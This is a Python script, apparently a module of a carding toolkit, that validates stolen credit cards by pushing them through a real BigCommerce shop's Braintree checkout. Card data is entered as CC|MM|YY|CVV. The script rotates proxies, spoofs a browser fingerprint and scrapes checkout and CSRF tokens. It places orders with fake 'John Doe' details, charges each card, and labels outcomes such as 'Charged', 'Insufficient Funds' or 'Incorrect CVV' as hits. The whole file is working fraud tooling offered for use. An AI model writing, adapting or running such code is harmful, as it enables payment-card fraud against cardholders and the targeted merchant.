"""bc_612.py — BigCommerce Braintree Cards (612vermont.com)."""
from __future__ import annotations

import base64
import json
import os
import random
import re
import time
import uuid

import urllib3
from curl_cffi import requests
from requests_toolbelt.multipart.encoder import MultipartEncoder

try:
    from gates.luma import (
        get_cached_bin_info, format_proxy_for_requests,
        get_proxy_display_name, get_available_proxy, release_proxy,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def get_available_proxy(ip_only=False): return None
    def release_proxy(p): pass

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SITE = "https://612vermont.com"
PRODUCT_ID = "189"
IMPERSONATE = "safari17_0"
SDK_VERSION = "1.849.0"
DEBUG = os.environ.get("DEBUG_BC612") == "1"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36"

_FUNDS = ("insufficient", "not enough", "funds", "over limit")
_CCN = ("cvc", "cvv", "security code", "cvv2", "card code",
        "could not be verified", "verification failed", "verify your card",
        "card verification", "double check")
_EXPIRED = ("expired", "expiry", "expiration")
_OTP = ("three_d_secure", "3ds", "3d secure", "verification", "authentication", "challenge")


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown"),
        }
    except Exception:
        return {}


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


def _csrf_h(s, extra=None):
    """Read FRESH cf/xsrf from session and merge with extra headers."""
    h = dict(extra or {})
    cf = s.cookies.get("SF-CSRF-TOKEN")
    xsrf = s.cookies.get("XSRF-TOKEN")
    if cf: h["x-sf-csrf-token"] = cf
    if xsrf: h["x-xsrf-token"] = xsrf
    return h


_AUTH_ERR = ("unauthorized", "forbidden", "invalid token", "expired token",
             "token expired", "authentication failed", "jwt",
             "unauthorized request", "access denied", "not authorized")

# BigCommerce/Braintree insufficient-funds signals
_IF_CODES = {
    "2001", "2002", "2003",             # Braintree processor codes
    "51", "61", "65",                    # ISO 8583
    "insufficient_funds", "insufficient-funds",
    "insufficient_funds_code",
    "insufficient_funds_for_purchase",
}
# Issuers often mask insufficient funds as one of these
_SOFT_DECLINE = (
    "do not honor", "do_not_honor", "do-not-honor",
    "do not honour", "processor declined",
    "processor_declined", "generic_decline",
    "call issuer", "call_issuer",
    "pickup_card", "pick up card",
    "restricted card", "not authorized",
)


_SOFT_DECLINE_CODES = {"transaction_declined", "do_not_honor", "processor_declined",
                       "generic_decline", "fraud", "pickup_card"}

def _classify_errors(errors, card_info=None):
    if not errors:
        return "declined", "Unknown error", "DECLINED"
    if isinstance(errors, dict):
        errors = [errors]

    codes, msgs, proc_codes = [], [], []
    for e in errors:
        if isinstance(e, dict):
            codes.append(str(e.get("code", "") or "").strip())
            msgs.append(str(e.get("message", "") or e.get("detail", "") or "").strip())
            proc_codes.append(str(e.get("processorResponseCode", "") or e.get("processor_response_code", "") or "").strip())
        else:
            msgs.append(str(e))

    combined = " ".join(codes + msgs + proc_codes).lower()
    summary = "; ".join(m for m in msgs if m) or "; ".join(c for c in codes if c) or "Declined"

    # Auth / infra
    if any(k in combined for k in _AUTH_ERR): return "error", summary, "ERROR"

    # OTP
    if any(k in combined for k in _OTP): return "approved", summary, "OTP"

    # Explicit insufficient funds
    all_codes = set(c for c in (codes + proc_codes) if c)
    if all_codes & _IF_CODES:
        matched = ",".join(sorted(all_codes & _IF_CODES))
        return "approved", f"Insufficient Funds [{matched}]", "INSUFFICIENT_FUNDS"
    if any(k in combined for k in _FUNDS):
        return "approved", "Insufficient Funds", "INSUFFICIENT_FUNDS"

    # CVV / expired
    if any(k in combined for k in _CCN):
        return "approved", "Incorrect CVV/CVC", "CCN"
    if any(k in combined for k in _EXPIRED):
        return "approved", "Expired Card", "EXPIRED"
    return "declined", summary, "DECLINED"

def _parse_payment_response(r, card_info=None):
    if r is None:
        return "error", "Payment network error", "ERROR"
    if DEBUG:
        print(f"[DEBUG _submit_payment] status={r.status_code} body={r.text[:400]}")
    try:
        j = r.json()
    except Exception:
        return ("approved", "Charged", "CHARGE") if r.status_code in (200, 201) else \
               ("declined", f"HTTP {r.status_code}", "DECLINED")

    # 3DS challenge (this site's shape: three_ds_result.payer_auth_request)
    tds = j.get("three_ds_result") or {}
    if isinstance(tds, dict) and (tds.get("payer_auth_request") or tds.get("acs_url")):
        return "approved", "3DS required (OTP)", "OTP"
    if isinstance(j, dict) and j.get("three_d_secure"):
        return "approved", "3DS required (OTP)", "OTP"

    if r.status_code in (200, 201):
        if j.get("success") is True or j.get("transaction_id") or j.get("id"):
            tx = j.get("transaction_id") or j.get("id") or ""
            return "approved", f"Charged {tx}".strip(), "CHARGE"
        if not j.get("errors") and not j.get("message"):
            return "approved", "Charged", "CHARGE"

    if j.get("errors"):
        return _classify_errors(j["errors"], card_info=card_info)
    if j.get("title") or j.get("detail"):
        return _classify_errors([{"message": j.get("title") or j.get("detail")}], card_info=card_info)
    return "declined", json.dumps(j, default=str)[:150], "DECLINED"

def _make_session(proxy_str):
    s = requests.Session(impersonate=IMPERSONATE)
    if proxy_str:
        try:
            p = format_proxy_for_requests(proxy_str)
            if p:
                s.proxies = p
        except Exception:
            pass
    return s


def _add_to_cart(s):
    """Variant-aware: try Storefront API first (handles products with options)."""
    try:
        s.get(f"{SITE}/", timeout=20)
    except Exception:
        pass

    # Method 1: Storefront Cart API with variant_id (works for products with options)
    variant_id = _get_default_variant_id(s, PRODUCT_ID)
    if DEBUG:
        print(f"[DEBUG _add_to_cart] pid={PRODUCT_ID} variant={variant_id}")
    cart_id, item_id, hash_ = _add_to_cart_via_storefront_api(s, PRODUCT_ID, variant_id)
    if cart_id and item_id:
        return cart_id, item_id, hash_

    # Method 2: GET add (site's own cart link — works if product has default variant)
    try:
        r = s.get(f"{SITE}/cart.php?action=add&product_id={PRODUCT_ID}",
                  timeout=30, allow_redirects=True,
                  headers={"referer": f"{SITE}/", "accept": "text/html"})
        if DEBUG:
            print(f"[DEBUG _add_to_cart GET] status={r.status_code} len={len(r.text)}")
    except Exception as e:
        if DEBUG:
            print(f"[DEBUG _add_to_cart GET] err: {e}")

    # Verify via current-cart API
    for _ in range(2):
        h = _csrf_h(s, {"accept": "application/vnd.bc.v1+json"})
        try:
            r2 = s.get(f"{SITE}/api/storefront/carts/current",
                       params={"include": "lineItems.physicalItems.options"},
                       headers=h, timeout=15)
            if DEBUG:
                print(f"[DEBUG _add_to_cart current] status={r2.status_code}")
            if r2.status_code == 200:
                j = r2.json()
                cart_id = j.get("id")
                items = (j.get("lineItems") or {}).get("physicalItems") or []
                if cart_id and items:
                    return cart_id, items[0].get("id"), items[0].get("hash")
        except Exception as e:
            if DEBUG:
                print(f"[DEBUG _add_to_cart current] err: {e}")
        time.sleep(0.5)

    # Method 3: POST remote/v1/cart/add
    cf = s.cookies.get("SF-CSRF-TOKEN")
    xsrf = s.cookies.get("XSRF-TOKEN")

    m = MultipartEncoder({"action": "add", "product_id": PRODUCT_ID, "qty[]": "1"})
    h = {
        "content-type": m.content_type,
        "origin": SITE, "referer": f"{SITE}/",
        "x-requested-with": "stencil-utils", "accept": "*/*",
    }
    if cf: h["x-sf-csrf-token"] = cf
    if xsrf: h["x-xsrf-token"] = xsrf
    try:
        r = s.post(f"{SITE}/remote/v1/cart/add", headers=h,
                   data=m.to_string(), timeout=30)
        if DEBUG:
            print(f"[DEBUG _add_to_cart POST] status={r.status_code} body={r.text[:400]}")
        if r.status_code == 200:
            j = r.json()
            data = j.get("data") or {}
            cart_id = data.get("cart_id")
            item = data.get("cart_item") or {}
            if cart_id and item.get("id"):
                return cart_id, item.get("id"), item.get("hash")
    except Exception as e:
        if DEBUG:
            print(f"[DEBUG _add_to_cart POST] err: {e}")

    return None, None, None

def _fetch_cart_details(s, cart_id):
    h = _csrf_h(s, {"accept": "application/vnd.bc.v1+json"})
    try:
        r = s.get(f"{SITE}/api/storefront/carts/{cart_id}",
                  params={"include": "lineItems.physicalItems.options"},
                  headers=h, timeout=20)
        if r.status_code != 200:
            return None
        j = r.json()
        items = (j.get("lineItems") or {}).get("physicalItems") or []
        if not items:
            return None
        it = items[0]
        price = float(it.get("salePrice") or it.get("listPrice") or 0)
        return {
            "name": it.get("name") or "Product",
            "sku": it.get("sku") or "",
            "price_cents": int(round(price * 100)),
            "variant_id": it.get("variantId") or 100,
            "currency": (j.get("currency") or {}).get("code") or "USD",
        }
    except Exception:
        return None


def _get_default_variant_id(s, product_id):
    """Query storefront API → first purchasable variant_id, or None."""
    h = _csrf_h(s, {"accept": "application/vnd.bc.v1+json"})
    for endpoint in (
        f"{SITE}/api/storefront/products/{product_id}",
        f"{SITE}/api/storefront/products/{product_id}?include=variants",
    ):
        try:
            r = s.get(endpoint, headers=h, timeout=15)
            if r.status_code != 200:
                continue
            data = r.json()
            variants = data.get("variants") or []
            if not variants:
                continue
            # prefer purchasable variants
            for v in variants:
                purchase = v.get("purchase") or {}
                if purchase.get("purchasable") is False:
                    continue
                vid = v.get("id") or v.get("variant_id")
                if vid:
                    if DEBUG:
                        print(f"[DEBUG _get_default_variant_id] pid={product_id} "
                              f"variant={vid} sku={v.get('sku')}")
                    return str(vid)
            # fallback: first variant anyway
            vid = variants[0].get("id") or variants[0].get("variant_id")
            if vid:
                return str(vid)
        except Exception as e:
            if DEBUG:
                print(f"[DEBUG _get_default_variant_id] err: {e}")
    return None


def _add_to_cart_via_storefront_api(s, product_id, variant_id):
    """POST /api/storefront/carts with lineItems → cart_id, item_id, hash."""
    h = _csrf_h(s, {
        "accept": "application/vnd.bc.v1+json",
        "content-type": "application/json",
        "origin": SITE,
        "referer": f"{SITE}/",
        "x-requested-with": "XMLHttpRequest",
    })
    line_item = {"quantity": 1}
    if variant_id:
        try:
            line_item["variantId"] = int(variant_id)
        except (ValueError, TypeError):
            line_item["productId"] = int(product_id)
    else:
        try:
            line_item["productId"] = int(product_id)
        except (ValueError, TypeError):
            return None, None, None

    body = {"lineItems": [line_item]}
    try:
        r = s.post(f"{SITE}/api/storefront/carts", headers=h, json=body, timeout=20)
        if DEBUG:
            print(f"[DEBUG _add_to_cart_api] status={r.status_code} body={r.text[:400]}")
        if r.status_code in (200, 201):
            j = r.json()
            cart_id = j.get("id")
            items = (j.get("lineItems") or {}).get("physicalItems") or []
            if cart_id and items:
                return cart_id, items[0].get("id"), items[0].get("hash")
    except Exception as e:
        if DEBUG:
            print(f"[DEBUG _add_to_cart_api] err: {e}")
    return None, None, None


def _activate_braintree(s):
    """Retries up to 3× — on 404, re-do GET cart add (refreshes CSRF cookies)."""
    for attempt in range(3):
        h = _csrf_h(s, {
            "accept": "application/vnd.bc.v1+json",
            "x-api-internal": "This API endpoint is for internal use only and may change in the future",
            "x-checkout-sdk-version": SDK_VERSION,
            "origin": SITE, "referer": f"{SITE}/checkout",
        })
        try:
            r = s.get(f"{SITE}/api/storefront/payments/braintree",
                      headers=h, timeout=20)
            if DEBUG:
                print(f"[DEBUG _activate] attempt {attempt+1} = {r.status_code}")
            if r.status_code == 200:
                return r.json()
            if attempt < 2:
                # Re-do GET cart add — this refreshes SF-CSRF + XSRF cookies
                try:
                    s.get(f"{SITE}/cart.php?action=add&product_id={PRODUCT_ID}",
                          timeout=30, allow_redirects=True,
                          headers={"referer": f"{SITE}/", "accept": "text/html"})
                except Exception:
                    pass
                time.sleep(1.5)
        except Exception as e:
            if DEBUG:
                print(f"[DEBUG _activate] err: {e}")
            time.sleep(1)
    return None


def _decode_auth_token(token_b64):
    try:
        dec = base64.b64decode(token_b64).decode("utf-8", "ignore")
        m = re.search(r'"authorizationFingerprint":"([^"]+)"', dec)
        return m.group(1) if m else None
    except Exception:
        return None

def _get_checkout(s):
    # No intermediate requests — straight to checkout (like debug_order3.py)
    r = s.get(f"{SITE}/checkout", timeout=30, allow_redirects=True,
              headers={"accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                       "referer": f"{SITE}/cart.php"})
    if r.status_code != 200:
        if DEBUG: print(f"[DEBUG _get_checkout] status={r.status_code}")
        return None
    html = r.text
    if DEBUG:
        with open("checkout_612.html", "w", encoding="utf-8") as f:
            f.write(html)
        print(f"[DEBUG _get_checkout] len={len(html)} saved")

    ck = re.search(r'"checkoutId":"([^"]+)"', html)
    if not ck:
        return None

    auth_fp = None
    for m in re.finditer(r'"token":"([^"]+)"', html):
        fp = _decode_auth_token(m.group(1))
        if fp:
            auth_fp = fp
            break
    if not auth_fp:
        return None

    store_hash = None
    m = re.search(r'cdn\d+\.bigcommerce\.com/s-([a-z0-9]+)', html)
    if m: store_hash = m.group(1)
    if not store_hash:
        m = re.search(r'"storeHash"\s*:\s*"([a-z0-9]+)"', html)
        if m: store_hash = m.group(1)
    store_id = None
    m = re.search(r'"storeId"\s*:\s*"?(\d+)"?', html)
    if m: store_id = m.group(1)
    store_name = None
    m = re.search(r'"storeName"\s*:\s*"([^"]+)"', html)
    if m: store_name = m.group(1)
    sdk = SDK_VERSION
    m = re.search(r'"checkoutSdkVersion"\s*:\s*"([^"]+)"', html)
    if m: sdk = m.group(1)

    return {
        "checkout_id": ck.group(1),
        "auth_fp": auth_fp,
        "store_hash": store_hash,
        "store_id": store_id,
        "store_name": store_name,
        "sdk": sdk,
    }


def _set_billing(s, checkout_id, email, sdk):
    h = _csrf_h(s, {
        "accept": "application/vnd.bc.v1+json",
        "content-type": "application/json",
        "origin": SITE, "referer": f"{SITE}/checkout",
        "x-checkout-sdk-version": sdk,
    })
    params = {"include": "cart.lineItems.physicalItems.options,cart.lineItems.digitalItems.options,customer,promotions.banners"}
    try:
        r = s.post(f"{SITE}/api/storefront/checkouts/{checkout_id}/billing-address",
                   params=params, headers=h, json={"email": email}, timeout=30)
        if r.status_code not in (200, 201):
            if DEBUG: print(f"[DEBUG _set_billing POST] {r.status_code}: {r.text[:200]}")
            return None
        j = r.json()
        new_id = j.get("id", checkout_id)
        billing_id = (j.get("billingAddress") or {}).get("id")
        if not billing_id:
            return None
        addr = {
            "firstName": "John", "lastName": "Doe", "company": "",
            "phone": "+12025551234", "address1": "123 Main St", "address2": "",
            "city": "New York", "countryCode": "US", "stateOrProvince": "",
            "postalCode": "10080", "shouldSaveAddress": True,
            "stateOrProvinceCode": "NY", "customFields": [], "email": email,
        }
        r2 = s.put(f"{SITE}/api/storefront/checkouts/{new_id}/billing-address/{billing_id}",
                   params=params, headers=h, json=addr, timeout=30)
        if r2.status_code not in (200, 201):
            if DEBUG: print(f"[DEBUG _set_billing PUT] {r2.status_code}: {r2.text[:200]}")
            return None
        return r2.json().get("id", new_id)
    except Exception as e:
        if DEBUG: print(f"[DEBUG _set_billing] err: {e}")
        return None


def _set_consignment(s, checkout_id, item_id, sdk):
    h = _csrf_h(s, {
        "accept": "application/vnd.bc.v1+json",
        "content-type": "application/json",
        "origin": SITE, "referer": f"{SITE}/checkout",
        "x-checkout-sdk-version": sdk,
    })
    params = {"include": "consignments.availableShippingOptions,cart.lineItems.physicalItems.options,cart.lineItems.digitalItems.options,customer,promotions.banners,0"}
    body = [{
        "address": {
            "firstName": "John", "lastName": "Doe", "company": "",
            "phone": "+12025551234", "address1": "123 Main St", "address2": "",
            "city": "New York", "countryCode": "US", "stateOrProvince": "",
            "postalCode": "10080", "shouldSaveAddress": True,
            "stateOrProvinceCode": "NY", "customFields": [],
        },
        "lineItems": [{"itemId": item_id, "quantity": 1}],
    }]
    try:
        r = s.post(f"{SITE}/api/storefront/checkouts/{checkout_id}/consignments",
                   params=params, headers=h, json=body, timeout=30)
        if r.status_code not in (200, 201):
            if DEBUG: print(f"[DEBUG _set_consignment POST] {r.status_code}: {r.text[:200]}")
            return None, None
        j = r.json()
        new_id = j.get("id", checkout_id)
        cons = j.get("consignments") or []
        if not cons: return None, None
        consignment_id = cons[0].get("id")
        opts = cons[0].get("availableShippingOptions") or []
        if not consignment_id or not opts: return None, None
        ship_id = opts[0].get("id")
        ship_cost = int(round(float(opts[0].get("cost") or 0) * 100))
        r2 = s.put(f"{SITE}/api/storefront/checkouts/{new_id}/consignments/{consignment_id}",
                   params={"include": "consignments.availableShippingOptions"},
                   headers=h, json={"shippingOptionId": ship_id}, timeout=30)
        if r2.status_code not in (200, 201):
            return None, None
        return r2.json().get("id", new_id), ship_cost
    except Exception as e:
        if DEBUG: print(f"[DEBUG _set_consignment] err: {e}")
        return None, None


def _create_order(s, checkout_id, auth_fp, sdk):
    h = _csrf_h(s, {
        "accept": "application/json, text/plain, */*",
        "content-type": "application/json",
        "origin": SITE, "referer": f"{SITE}/checkout",
        "x-checkout-sdk-version": sdk,
        "x-checkout-variant": auth_fp,
    })
    try:
        r = s.post(f"{SITE}/internalapi/v1/checkout/order",
                   headers=h, json={"cartId": checkout_id, "customerMessage": ""},
                   timeout=30)
        if DEBUG:
            print(f"[DEBUG _create_order] status={r.status_code} "
                  f"token_hdr={'yes' if (r.headers.get('token') or r.headers.get('Token')) else 'no'}")
        if r.status_code not in (200, 201):
            if DEBUG:
                print(f"[DEBUG _create_order] FAIL {r.status_code}: {r.text[:400]}")
            return None
        jwt = r.headers.get("token") or r.headers.get("Token")
        if DEBUG:
            print(f"[DEBUG _create_order] OK status={r.status_code} "
                  f"jwt={'yes' if jwt else 'no'} body={r.text[:200]}")
        j = r.json()
        order = (j.get("data") or {}).get("order") or {}
        order_id = order.get("orderId") or order.get("id")
        return {
            "order_id": order_id,
            "callback_url": order.get("callbackUrl") or "",
            "order_token": order.get("token"),
            "jwt": jwt,
        }
    except Exception as e:
        if DEBUG: print(f"[DEBUG _create_order] err: {e}")
        return None

def _decode_jwt_data(jwt):
    """Decode BC JWT → dict. Authoritative source for store_id, order_id, amount."""
    try:
        raw = jwt.split(" ", 1)[-1]
        parts = raw.split(".")
        if len(parts) < 2: return {}
        payload = parts[1]
        pad = 4 - len(payload) % 4
        if pad != 4: payload += "=" * pad
        data = json.loads(base64.urlsafe_b64decode(payload))
        return data if isinstance(data, dict) else {}
    except Exception:
        return {}


def _decode_jwt_amount(jwt):
    data = _decode_jwt_data(jwt)
    inner = data.get("data") or {}
    amt = inner.get("amount")
    try:
        return int(amt) if amt else None
    except (ValueError, TypeError):
        return None

def _tokenize(auth_fp, cc, mm, yy, cvv, proxy_str=None):
    session_id = str(uuid.uuid4())
    payload = {
        "clientSdkMetadata": {"source": "client", "integration": "custom",
                              "sessionId": session_id},
        "query": ("mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) "
                  "{ tokenizeCreditCard(input: $input) { token } }"),
        "variables": {"input": {"creditCard": {
            "number": cc, "expirationMonth": mm, "expirationYear": yy,
            "cvv": cvv, "cardholderName": "John Doe",
            "billingAddress": {"countryName": "United States",
                                "postalCode": "10080", "streetAddress": "123 Main St"},
        }, "options": {"validate": False}}},
        "operationName": "TokenizeCreditCard",
    }
    h = {
        "accept": "*/*",
        "authorization": f"Bearer {auth_fp}",
        "braintree-version": "2018-05-10",
        "content-type": "application/json",
        "origin": "https://assets.braintreegateway.com",
        "referer": "https://assets.braintreegateway.com/",
    }
    kw = {"headers": h, "json": payload, "timeout": 30, "impersonate": IMPERSONATE}
    if proxy_str:
        try:
            p = format_proxy_for_requests(proxy_str)
            if p: kw["proxies"] = p
        except Exception:
            pass
    try:
        r = requests.post("https://payments.braintree-api.com/graphql", **kw)
    except Exception as e:
        return None, f"Braintree network: {str(e)[:80]}", session_id
    try:
        j = r.json()
    except Exception:
        return None, f"Braintree non-json: {r.text[:100]}", session_id
    if "errors" in j:
        errs = j["errors"]
        msg = str(errs[0].get("message", "Unknown"))[:150] if isinstance(errs, list) and errs else "Braintree error"
        return None, msg, session_id
    try:
        return j["data"]["tokenizeCreditCard"]["token"], None, session_id
    except (KeyError, TypeError):
        return None, "No token in response", session_id


def _submit_payment(s, jwt, order_data, checkout, cc_token, cart, session_id, shipping_cents):
    # ── Authoritative values from JWT (not from HTML regex) ──
    jwt_data = _decode_jwt_data(jwt)
    jwt_inner = jwt_data.get("data") or {}
    actual_amount = int(jwt_inner.get("amount") or 0) or (cart["price_cents"] + (shipping_cents or 0))
    actual_store_id = str(jwt_inner.get("store_id") or checkout.get("store_id") or "")
    actual_order_id = str(jwt_inner.get("order_id") or order_data["order_id"])
    actual_currency = jwt_inner.get("currency") or cart["currency"]

    # ── Split amount correctly: subtotal + tax + shipping = grand_total ──
    subtotal_cents = cart["price_cents"]
    shipping_cents = shipping_cents or 0
    tax_cents = max(actual_amount - subtotal_cents - shipping_cents, 0)
    if subtotal_cents + shipping_cents + tax_cents != actual_amount:
        subtotal_cents = max(actual_amount - shipping_cents - tax_cents, 0)

    if DEBUG:
        print(f"[DEBUG _submit_payment] amount={actual_amount} "
              f"subtotal={subtotal_cents} tax={tax_cents} shipping={shipping_cents} "
              f"store_id={actual_store_id} order_id={actual_order_id}")

    notify = order_data["callback_url"] or f"{SITE}/checkout/order-confirmation"
    payload = {
        "customer": {"geo_ip_country_code": "US"},
        "notify_url": notify,
        "order": {
            "billing_address": {
                "city": "New York", "country_code": "US", "country": "United States",
                "first_name": "John", "last_name": "Doe", "phone": "+12025551234",
                "state_code": "NY", "state": "New York", "street_1": "123 Main St",
                "zip": "10080", "email": "customer@example.com",
            },
            "coupons": [], "currency": actual_currency,
            "id": actual_order_id,
            "items": [{"variant_id": cart["variant_id"], "name": cart["name"],
                       "price": subtotal_cents, "unit_price": subtotal_cents,
                       "quantity": 1, "sku": cart["sku"]}],
            "shipping": [{"method": "Ground Shipping"}],
            "shipping_address": {
                "city": "New York", "country_code": "US", "country": "United States",
                "first_name": "John", "last_name": "Doe", "phone": "+12025551234",
                "state_code": "NY", "state": "New York", "street_1": "123 Main St",
                "zip": "10080",
            },
            "token": order_data["order_token"],
            "totals": {"grand_total": actual_amount, "handling": 0,
                       "shipping": shipping_cents, "subtotal": subtotal_cents,
                       "tax": tax_cents},
        },
        "payment": {
            "device_info": json.dumps({"correlation_id": session_id[:24]}),
            "gateway": "braintree", "notify_url": notify,
            "vault_payment_instrument": False, "method": "credit-card",
            "credit_card_token": {"token": cc_token},
        },
        "store": {
            "hash": checkout["store_hash"] or "",
            "id": actual_store_id,
            "name": checkout["store_name"] or "",
        },
    }
    h = {
        "accept": "application/json",
        "accept-language": "en-US,en;q=0.9",
        "authorization": jwt,
        "cache-control": "no-cache",
        "content-type": "application/json",
        "origin": SITE,
        "pragma": "no-cache",
        "referer": f"{SITE}/",
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": UA,
    }
    try:
        r = s.post("https://payments.bigcommerce.com/api/public/v1/orders/payments",
                   headers=h, json=payload, timeout=45)
        if DEBUG:
            print(f"[DEBUG _submit_payment] status={r.status_code} body={r.text[:600]}")
        return r
    except Exception as e:
        if DEBUG: print(f"[DEBUG _submit_payment] err: {e}")
        return None


def bc_612_check(ccx, proxy_str=None):
    using_default = False
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default = bool(proxy_str)

    proxy_display = "Direct"
    if proxy_str:
        try: proxy_display = get_proxy_display_name(proxy_str)
        except Exception: proxy_display = proxy_str

    try:
        parts = re.sub(r"[^0-9|]+", "", str(ccx or "")).split("|")
        if len(parts) < 4:
            return _ret("declined", "Invalid card format", "ERROR", {}, proxy_display)
        cc, mm, yy, cvv = (parts[0].strip(), parts[1].strip().zfill(2),
                           parts[2].strip(), parts[3].strip())
        if len(yy) == 4: yy = yy[-2:]
        else: yy = yy.zfill(2)
        if not cc.isdigit() or len(cc) < 12:
            return _ret("declined", "Invalid card number", "ERROR", {}, proxy_display)

        card_info = _bin_info(cc)
        s = _make_session(proxy_str)

        # 1. Cart (GET-only, matches probe_final.py)
        cart_id, item_id, _ = _add_to_cart(s)
        if not cart_id or not item_id:
            return _ret("error", "Add to cart failed", "ERROR", card_info, proxy_display)

        cart = _fetch_cart_details(s, cart_id) or {
            "name": "Product", "sku": "", "price_cents": 200,
            "variant_id": 100, "currency": "USD"
        }

        # 2. Activate (reads fresh cookies internally)
        if not _activate_braintree(s):
            return _ret("error", "Activate braintree failed", "ERROR", card_info, proxy_display)

        # 3. Checkout → token (with one full retry: re-add cart + re-activate)
        checkout = _get_checkout(s)
        if not checkout:
            if DEBUG:
                print("[DEBUG] checkout failed — retrying with fresh cart + activate")
            try:
                s.get(f"{SITE}/cart.php?action=add&product_id={PRODUCT_ID}",
                      timeout=30, allow_redirects=True,
                      headers={"referer": f"{SITE}/", "accept": "text/html"})
            except Exception:
                pass
            _activate_braintree(s)
            time.sleep(1)
            checkout = _get_checkout(s)
        if not checkout:
            return _ret("error", "Checkout token extraction failed", "ERROR",
                        card_info, proxy_display)

        # 4. Billing
        email = f"user{random.randint(1000, 9999)}@example.com"
        cid2 = _set_billing(s, checkout["checkout_id"], email, checkout["sdk"])
        if not cid2:
            return _ret("error", "Billing address failed", "ERROR", card_info, proxy_display)

        # 5. Consignment
        cid3, shipping_cents = _set_consignment(s, cid2, item_id, checkout["sdk"])
        if not cid3:
            return _ret("error", "Consignment failed", "ERROR", card_info, proxy_display)
        if shipping_cents is None:
            shipping_cents = 0

        # 6. Order (returns orderId, not id)
        order = _create_order(s, cid3, checkout["auth_fp"], checkout["sdk"])
        if not order:
            return _ret("error", "Order creation failed (no HTTP response)", "ERROR", card_info, proxy_display)
        if not order.get("order_id"):
            return _ret("error", "Order creation failed (no orderId in body)", "ERROR", card_info, proxy_display)
        if not order.get("jwt"):
            return _ret("error", "Order creation failed (no JWT in header)", "ERROR", card_info, proxy_display)

        # 7. Tokenize
        cc_token, err, session_id = _tokenize(checkout["auth_fp"], cc, mm, yy, cvv, proxy_str)
        if not cc_token:
            low = (err or "").lower()
            if any(k in low for k in _FUNDS):   return _ret("approved", err, "INSUFFICIENT_FUNDS", card_info, proxy_display)
            if any(k in low for k in _CCN):     return _ret("approved", err, "CCN", card_info, proxy_display)
            if any(k in low for k in _EXPIRED): return _ret("approved", err, "EXPIRED", card_info, proxy_display)
            return _ret("declined", err or "Tokenize failed", "DECLINED", card_info, proxy_display)

        # 8. Submit
        r = _submit_payment(s, order["jwt"], order, checkout, cc_token,
                            cart, session_id, shipping_cents)
        status, msg, rt = _parse_payment_response(r, card_info=card_info)
        return _ret(status, msg, rt, card_info, proxy_display)

    except Exception as e:
        return _ret("error", str(e)[:120], "ERROR", {}, proxy_display)
    finally:
        if using_default and proxy_str:
            try: release_proxy(proxy_str)
            except Exception: pass


if __name__ == "__main__":
    import sys
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px = sys.argv[2] if len(sys.argv) > 2 else None
    print(json.dumps(bc_612_check(raw, px), indent=2, ensure_ascii=False))